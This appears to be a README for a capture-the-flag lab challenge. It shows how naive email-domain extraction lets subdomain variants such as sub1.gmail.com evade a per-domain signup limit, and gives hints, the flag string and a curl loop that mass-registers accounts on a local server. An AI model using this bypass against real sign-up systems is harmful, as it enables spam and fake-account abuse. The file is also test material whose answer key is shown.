# Registration Spam — Hard (Email Domain Alias Bypass)
**Port:** 10303 | **Stack:** Node.js

## Real-World Context
IP is from the real socket (immutable). But a per-email-domain limit (2/domain) is defeated by subdomain variations — `user@sub1.gmail.com` is a different domain from `sub2.gmail.com` in a naive split-on-@ extraction.

## Objective
Bypass both IP (generous) and domain (2/domain) limits using subdomain email variations to create 10+ accounts.
Flag: `FLAG{registration_spam_hard_ok}`

## Hints
1. Try `attacker@gmail.com` twice — you hit the domain limit.
2. What about `attacker@sub1.gmail.com`? Is that the same domain as `gmail.com`?
3. Each subdomain variation creates a new domain counter entry.

## Curl Hints
```bash
for i in $(seq 1 12); do
  curl -s -X POST http://localhost:10303/api/signup -H "Content-Type: application/json" \
    -d "{\"username\":\"a$i\",\"email\":\"attacker@sub$i.gmail.com\",\"password\":\"x\"}" > /dev/null
done
curl http://localhost:10303/stats
```
